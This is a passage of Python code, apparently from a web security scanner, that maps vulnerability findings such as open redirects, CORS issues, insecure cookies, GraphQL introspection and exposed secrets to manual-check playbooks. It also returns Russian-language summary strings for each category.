    cat = str(finding.get("category") or "").lower().strip()
    if cat in PLAYBOOKS:
        return cat
    attack = str(ev.get("attack_type") or "").lower()
    if attack in PLAYBOOKS:
        return attack
    if attack == "secrets_path":
        return "env-exposure"
    blob = " ".join([cat, str(finding.get("title") or ""), str(finding.get("description") or "")]).lower()
    for key, keywords in _CATEGORY_KEYWORDS:
        if any(kw in blob for kw in keywords):
            mapped = key
            if mapped == "secrets":
                return "env-exposure"
            if mapped in PLAYBOOKS:
                return mapped
    if "redirect" in blob and "open" in blob:
        return "open_redirect"
    if ev.get("acao") or ev.get("test_origin"):
        return "cors"
    if ev.get("cookie_preview") or ev.get("missing"):
        return "insecure-cookie"
    if "introspection" in blob or ev.get("confirmed_graphql"):
        return "graphql_abuse"
    if ev.get("location") and "redirect" in blob:
        return "open_redirect"
    return None


def run_playbook(key: str | None, ctx: PlaybookCtx) -> list[dict[str, Any]]:
    if not key:
        return playbook_generic(ctx)
    fn = PLAYBOOKS.get(key)
    if not fn:
        return playbook_generic(ctx)
    if key == "open_redirect" and not ctx.param and ctx.ev.get("location"):
        return playbook_open_redirect_policy(ctx)
    return fn(ctx)


def summary_for_category(key: str | None, finding: dict[str, Any]) -> str | None:
    if not key:
        return None
    if key in SUMMARY_BY_CATEGORY:
        return SUMMARY_BY_CATEGORY[key]
    ev = finding.get("evidence") or {}
    param = ev.get("parameter")
    if param:
        return f"Ручная проверка `{key}` в параметре `{param}` — см. конкретные шаги ниже."
    return f"Ручная проверка категории `{key}` — см. конкретные шаги ниже."
